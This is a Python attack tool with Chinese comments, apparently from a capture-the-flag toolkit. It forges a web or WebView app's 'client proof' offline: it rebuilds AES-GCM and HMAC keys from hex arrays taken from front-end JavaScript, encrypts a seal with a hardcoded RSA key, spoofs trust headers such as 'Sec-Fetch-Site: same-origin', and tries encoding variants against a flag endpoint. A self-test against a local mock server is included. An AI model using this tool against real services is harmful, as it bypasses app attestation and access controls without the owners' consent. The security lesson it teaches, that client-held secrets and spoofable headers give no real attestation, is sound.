#!/usr/bin/env python3
"""webcrypto_proof.py —— 浏览器/WebView "客户端证明"离线复现（AES-GCM + HMAC + RSA-OAEP）

【触发条件（只看观察到的形状）】
  · 移动端/混合 App 的接口要求 `payload`/`proof`/`seal` 三个参数（或类似三元组）；
  · 首页下发 `Set-Cookie` 会话和一个 challenge，前端 JS 用 WebCrypto 生成参数；
  · 密钥材料全在前端：两段 hex 数组异或 = AES key / HMAC key；RSA 公钥硬编码；
  · 服务端还会看 `X-App-Resource`、`Sec-Fetch-Site` 之类**客户端可伪造**的头。

【核心判据】
  · "客户端证明"= 用公开材料做一次加密。拿到 JS 就能离线复现，不需要真机/WebView/deep link。
  · 三个必须逐字段对齐的点：① GCM 输出拼接顺序（nonce|tag|ct 还是 nonce|ct|tag）；
    ② HMAC 签的是明文还是 base64 后的 payload；③ RSA-OAEP 的 hash 与 JSON 数组顺序。
    本工具把 ①② 做成矩阵自动试，③ 由配置显式给。
  · 服务端把 `Sec-Fetch-Site: same-origin` 当"来自 App 内 WebView"的信任依据——
    这个头 curl 也能写；先补头再谈加密对不对。
  · 收不到 challenge 先看首页 HTML/JSON：challenge 常嵌在 iframe URL、meta、或
    `window.__DATA__` 里；会话 cookie 必须与 payload 里的 sid 一致。

用法:
  webcrypto_proof.py init --out cfg.json          # 生成配置模板
  webcrypto_proof.py run --config cfg.json [--verbose]
  webcrypto_proof.py --selftest
退出码: 0 拿到 flag/被接受 / 3 所有变体被拒（打印每个变体的响应与排查顺序）/ 1 配置错误
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

CFG_TEMPLATE = {
    "_说明": "把 JS 里的 hex 数组/PEM 填进来；字段名按目标实际接口改",
    "base_url": "http://target:3000",
    "entry_path": "/",
    "api_path": "/api/flag",
    "session_cookie": "ctf_session",
    "challenge_regex": r"challenge=([A-Za-z0-9%_\-=+/]{8,})",
    "api_key_field": "p",
    "headers": {"X-App-Resource": "<native binding 字符串>", "Sec-Fetch-Site": "same-origin"},
    "aes_key_arrays": ["<hex A>", "<hex B>"],
    "hmac_key_arrays": ["<hex H1>", "<hex H2>"],
    "rsa_public_pem_file": "./pub.pem",
    "seal_array": ["{sid}", "{challenge}", "{nonce}"],
    "payload_template": {"v": 1, "sid": "{sid}", "iat": "{iat}", "nonce": "{nonce}"},
    "payload_json_separators": [",", ":"],
    "gcm_nonce_len": 12,
    "response_flag_regex": r"[A-Za-z0-9_\-]{2,24}\{[ -~]{3,}\}",
}


def b64e(b: bytes) -> str:
    return base64.b64encode(b).decode()


def b64d(s: str) -> bytes:
    return base64.b64decode(s + "=" * (-len(s) % 4))


def xor_arrays(hexes: list[str]) -> bytes:
    out = None
    for h in hexes:
        b = bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", h))
        out = b if out is None else bytes(x ^ b[i % len(b)] for i, x in enumerate(out))
    if out is None:
        raise ValueError("aes/hmac 数组为空")
    return out


def fetch(url: str, headers: dict | None = None, timeout: int = 15):
    req = urllib.request.Request(url, headers={"User-Agent": "webcrypto-proof/1",
                                               **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(), dict(e.headers or {})
        except Exception:  # noqa: BLE001
            return e.code, b"", {}
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode(), {}


def build_once(cfg: dict, sid: str, challenge: str, nonce: str,
               gcm_order: str, hmac_msg: str) -> dict:
    from Crypto.Cipher import AES, PKCS1_OAEP
    from Crypto.PublicKey import RSA
    from Crypto.Hash import SHA256

    aes_key = xor_arrays(cfg["aes_key_arrays"])
    hmac_key = xor_arrays(cfg["hmac_key_arrays"])
    nonce_b = os.urandom(int(cfg.get("gcm_nonce_len", 12)))
    payload_obj = {k: (v.replace("{sid}", sid).replace("{challenge}", challenge)
                       .replace("{nonce}", nonce) if isinstance(v, str) else v)
                   for k, v in cfg["payload_template"].items()}
    sep = cfg.get("payload_json_separators", [",", ":"])
    plain = json.dumps(payload_obj, separators=(sep[0], sep[1])).encode()

    cipher = AES.new(aes_key, AES.MODE_GCM, nonce=nonce_b)
    ct, tag = cipher.encrypt_and_digest(plain)
    blob = nonce_b + tag + ct if gcm_order == "nonce-tag-ct" else nonce_b + ct + tag
    payload = b64e(blob)

    msg = plain if hmac_msg == "plain" else payload.encode()
    proof = b64e(hmac.new(hmac_key, msg, hashlib.sha256).digest())

    pem = open(cfg["rsa_public_pem_file"], "rb").read()
    pub = RSA.import_key(pem)
    seal_obj = [x.replace("{sid}", sid).replace("{challenge}", challenge)
                .replace("{nonce}", nonce) for x in cfg.get("seal_array", [])]
    seal = b64e(PKCS1_OAEP.new(pub, hashAlgo=SHA256).encrypt(
        json.dumps(seal_obj).encode()))
    return {"payload": payload, "proof": proof, "seal": seal,
            "variant": f"{gcm_order}/{hmac_msg}"}


def run(cfg: dict, verbose: bool = False) -> int:
    base = cfg["base_url"].rstrip("/")
    st, body, hdrs = fetch(base + cfg.get("entry_path", "/"))
    raw_headers = "\n".join(f"{k}: {v}" for k, v in hdrs.items())
    print(f"[entry] {base}{cfg.get('entry_path', '/')} → {st} {len(body)}B")
    # 会话
    sid = ""
    m = re.search(rf"{re.escape(cfg.get('session_cookie', 'ctf_session'))}=([^;,\s]+)",
                  raw_headers)
    if m:
        sid = m.group(1)
    if not sid:
        print("[!] 没找到会话 cookie；确认 session_cookie 名字（或先手工登录拿 cookie）")
    text = body.decode("utf-8", "replace")
    cm = re.search(cfg.get("challenge_regex", ""), text)
    challenge = urllib.parse.unquote(cm.group(1)) if cm else ""
    print(f"[session] sid={sid[:24]}{'...' if len(sid) > 24 else ''} "
          f"challenge={'found' if challenge else 'MISSING'}")
    if not challenge:
        print("[!] challenge 没匹配到：把 HEAD 响应里那一段贴进 challenge_regex；"
              "或用 --challenge 手工给（本工具只做一次 run）")
        return 1
    nonce = b64e(os.urandom(16))
    headers = {"Cookie": f"{cfg.get('session_cookie', 'ctf_session')}={sid}",
               **cfg.get("headers", {})}
    flag_rx = re.compile(cfg.get("response_flag_regex", r"\w+\{[ -~]{3,}\}"))
    tried = []
    for gcm_order in ("nonce-tag-ct", "nonce-ct-tag"):
        for hmac_msg in ("plain", "b64"):
            parts = build_once(cfg, sid, challenge, nonce, gcm_order, hmac_msg)
            q = {"payload": parts["payload"], "proof": parts["proof"],
                 "seal": parts["seal"]}
            key = cfg.get("api_key_field", "p")
            if key and key not in ("payload", ""):
                q = {key: parts["payload"], "proof": parts["proof"], "seal": parts["seal"]}
            url = base + cfg["api_path"] + "?" + urllib.parse.urlencode(q)
            st2, body2, _ = fetch(url, headers)
            txt = body2.decode("utf-8", "replace")
            hit = flag_rx.search(txt)
            print(f"  [{parts['variant']}] {st2} {len(body2)}B "
                  f"{'FLAG ' + hit.group(0) if hit else txt[:90]!r}")
            tried.append((parts["variant"], st2, txt[:200]))
            if hit:
                print(f"\n[HIT] {hit.group(0)}  (variant={parts['variant']})")
                return 0
            if verbose:
                print(f"      url={url[:200]}")
    print("\n[miss] 所有变体被拒。按顺序排查：\n"
          "  1) 头：`Sec-Fetch-Site: same-origin`、`X-App-Resource` 是否齐（先补头再谈加密）；\n"
          "  2) sid：payload 里的 sid 必须与 Cookie 一致；challenge 是否已过期/一次性；\n"
          "  3) 密钥：两段数组的异或顺序、长度（AES 16/32；HMAC 32）；\n"
          "  4) 编码：GCM 拼接顺序、HMAC 签明文还是 base64、seal 数组顺序/JSON 分隔符；\n"
          "  5) 服务端可能还要 nonce 回显或时间窗口。\n"
          "  下一步：直接读前端 JS（`tools/webprobe/srcmap.py`/`jseval.py`）逐行对齐，"
          "别继续猜变体。")
    return 3


def cmd_init(a) -> int:
    cfg = dict(CFG_TEMPLATE)
    json.dump(cfg, open(a.out, "w"), ensure_ascii=False, indent=1)
    print(f"[ok] 配置模板 → {a.out}；填 aes/hmac 数组与 pem 后 `run --config {a.out}`")
    return 0


def cmd_run(a) -> int:
    cfg = json.load(open(a.config))
    return run(cfg, a.verbose)


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import tempfile
    import threading
    from Crypto.Cipher import AES, PKCS1_OAEP
    from Crypto.PublicKey import RSA
    from Crypto.Hash import SHA256

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    td = tempfile.TemporaryDirectory()
    rsa_key = RSA.generate(2048)
    pem_path = os.path.join(td.name, "pub.pem")
    open(pem_path, "wb").write(rsa_key.publickey().export_key())
    A = bytes(range(16))
    B = bytes((i * 7 + 3) % 256 for i in range(16))
    aes_key = bytes(x ^ y for x, y in zip(A, B))
    H1 = bytes((i * 11 + 5) % 256 for i in range(32))
    H2 = bytes((i * 13 + 9) % 256 for i in range(32))
    hmac_key = bytes(x ^ y for x, y in zip(H1, H2))
    state = {"sid": "sess-abc123", "challenge": "ch-9876543210xyz"}

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            sp = urllib.parse.urlsplit(self.path)
            if sp.path == "/":
                body = (f"<html><iframe src=\"appassets/x.html?c={state['challenge']}\">"
                        f"</iframe></html>").encode()
                self.send_response(200)
                self.send_header("Set-Cookie", f"ctf_session={state['sid']}; Path=/")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
                return
            if sp.path == "/api/flag":
                q = dict(urllib.parse.parse_qsl(sp.query))
                need_headers = {"X-App-Resource": "bind-1", "Sec-Fetch-Site": "same-origin"}
                for k, v in need_headers.items():
                    if self.headers.get(k) != v:
                        return self._send(403, b'{"error":"bad origin"}')
                try:
                    payload = b64d(q["payload"])
                    nonce, tag, ct = payload[:12], payload[12:28], payload[28:]
                    c = AES.new(aes_key, AES.MODE_GCM, nonce=nonce)
                    plain = c.decrypt_and_verify(ct, tag)
                    if not hmac.compare_digest(
                            hmac.new(hmac_key, plain, hashlib.sha256).digest(),
                            b64d(q["proof"])):
                        return self._send(403, b'{"error":"bad proof"}')
                    obj = json.loads(plain)
                    if obj.get("sid") != state["sid"]:
                        return self._send(403, b'{"error":"sid mismatch"}')
                    seal_plain = PKCS1_OAEP.new(rsa_key, hashAlgo=SHA256).decrypt(
                        b64d(q["seal"]))
                    arr = json.loads(seal_plain)
                    if arr[1] != state["challenge"]:
                        return self._send(403, b'{"error":"challenge mismatch"}')
                    return self._send(200, b'{"flag":"TEST{webcrypto_proof_ok}"}')
                except Exception as e:  # noqa: BLE001
                    return self._send(403, json.dumps({"error": str(e)[:60]}).encode())
            self._send(404, b"no")

        def _send(self, st, body):
            self.send_response(st)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        cfg = {
            "base_url": base, "entry_path": "/", "api_path": "/api/flag",
            "session_cookie": "ctf_session",
            "challenge_regex": r"\?c=([A-Za-z0-9_\-]{8,})",
            "api_key_field": "payload",
            "headers": {"X-App-Resource": "bind-1", "Sec-Fetch-Site": "same-origin"},
            "aes_key_arrays": [A.hex(), B.hex()],
            "hmac_key_arrays": [H1.hex(), H2.hex()],
            "rsa_public_pem_file": pem_path,
            "seal_array": ["{sid}", "{challenge}", "{nonce}"],
            "payload_template": {"v": 1, "sid": "{sid}", "iat": "{iat}", "nonce": "{nonce}"},
            "payload_json_separators": [",", ":"],
            "gcm_nonce_len": 12,
            "response_flag_regex": r"[A-Za-z0-9_\-]{2,24}\{[ -~]{3,}\}",
        }
        chk("标准链（nonce-tag-ct + HMAC(plain)）命中", run(cfg) == 0)

        # 反例：缺伪造头 → 403，且工具必须诚实返回 3
        cfg2 = dict(cfg)
        cfg2["headers"] = {"X-App-Resource": "bind-1"}
        chk("缺 Sec-Fetch-Site 时不假命中", run(cfg2) == 3)

        # 反例：AES 数组错 → 3
        cfg3 = dict(cfg)
        cfg3["aes_key_arrays"] = [A.hex(), bytes(16).hex()]
        chk("错误 AES 材料不假命中", run(cfg3) == 3)
    finally:
        srv.shutdown()
        td.cleanup()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="WebCrypto 客户端证明离线复现")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("init")
    p.add_argument("--out", default="cfg.json")
    p.set_defaults(fn=cmd_init)
    p = sub.add_parser("run")
    p.add_argument("--config", required=True)
    p.add_argument("--verbose", action="store_true")
    p.set_defaults(fn=cmd_run)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
